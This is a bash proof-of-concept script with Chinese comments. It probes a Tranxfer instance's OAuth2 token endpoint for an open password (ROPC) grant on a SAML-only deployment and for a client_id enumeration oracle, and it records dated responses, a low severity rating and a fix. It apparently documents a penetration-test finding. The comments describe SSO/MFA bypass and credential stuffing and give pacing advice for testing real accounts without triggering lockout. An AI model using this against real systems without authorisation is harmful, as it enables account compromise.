#!/usr/bin/env bash
# Tranxfer OAuth2 ROPC 开放面差分探测（只读，5 个请求，间隔 2s）
# 用法: bash tranxfer_oauth_ropc_probe.sh https://<TARGET_HOST>
# 判据见文末。只用假账号，不做任何真实口令尝试。
set -u
T="${1:?usage: $0 https://HOST}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
CT='Content-Type: application/x-www-form-urlencoded'

post () {  # $1=label  $2=data
  echo "== $1"
  curl -sS --noproxy '*' --http2 -m 20 -A "$UA" -X POST -H "$CT" \
       -o /tmp/.tx_body.$$ -w 'HTTP %{http_code}  %{size_download}B  ' --data "$2" "$T/oauth/token"
  head -c 300 /tmp/.tx_body.$$; echo; sleep 2
}

echo "== 0) 实例认证声明（对照用）"
curl -sS --noproxy '*' --http2 -m 20 -A "$UA" -o /tmp/.tx_cfg.$$ -w 'HTTP %{http_code}  %{size_download}B\n' \
     "$T/api/v3/common/company-settings"
head -c 500 /tmp/.tx_cfg.$$; echo

post "1) client_credentials @ front  (期望 400 unauthorized_client = 端点与客户端有效)" \
     'grant_type=client_credentials&client_id=front'
post "2) password @ front            (期望 400 invalid_grant      = ROPC 已开放，真实凭证校验)" \
     'grant_type=password&client_id=front&username=test@example.com&password=x'
post "3) password @ 未注册 client   (期望 401 invalid_client     = 阴性对照/oracle)" \
     'grant_type=password&client_id=shaadow&username=test@example.com&password=x'
post "4) password @ o365            (期望 400 invalid_grant      = 第二个已注册公共客户端)" \
     'grant_type=password&client_id=o365&username=test@example.com&password=x'

rm -f /tmp/.tx_body.$$ /tmp/.tx_cfg.$$
echo
echo "判据:"
echo "  (2) invalid_grant 且 (3) invalid_client 同时成立 => 纯 SAML 实例上 ROPC 对公共客户端开放（auth-bypass 成立）"
echo "  (1) unauthorized_client => 该客户端未开 client_credentials，故 (2) 的 invalid_grant 不是全局放行造成的"
echo "  若 (2) 也回 unauthorized_client => 该 client 未开 password grant，换 client_id 再试，不要直接判否"
echo "  注意: Tranxfer 原生有登录失败锁定，真实账号验证务必 >=5s/次且仅少量样本"

# ─────────────────────────────────────────────────────────────
# 实测原始回显（2026-11-09，task#7 / finding#440，HTTP/2）
# ─────────────────────────────────────────────────────────────
# POST /oauth/token  grant_type=client_credentials&client_id=front
#   HTTP 400 {"error":"unauthorized_client"}
# POST /oauth/token  grant_type=password&client_id=front&username=test@example.com&password=x
#   HTTP 400 {"error":"invalid_grant"}
# POST /oauth/token  grant_type=password&client_id=shaadow&username=test@example.com&password=x
#   HTTP 401 {"error":"invalid_client"}
# POST /oauth/token  grant_type=password&client_id=o365&username=test@example.com&password=x
#   HTTP 400 {"error":"invalid_grant"}
# GET  /api/v3/common/company-settings
#   HTTP 200 [{...,"key":"AUTHENTICATION_MODE","value":"SAML"},
#             {...,"key":"SAML_ACTIVE","value":"Y"}, ...]
#
# 结论: 实例自述仅 SAML 登录，却对公共客户端 front / o365 开放 password(ROPC) grant。
#       攻击者可绕开门户 SSO/MFA 语义，直接对本地口令做在线校验与凭据填充；
#       同时以 invalid_grant/invalid_client 差分枚举 client_id 注册情况。
#       本测试未提交任何真实账号口令、未取得 access_token → 定级 low。
#
# 修复建议: 纯 SAML 部署下关闭 password / mfa / terms 等本地 grant；
#           至少对公共客户端（front、o365）禁用 ROPC。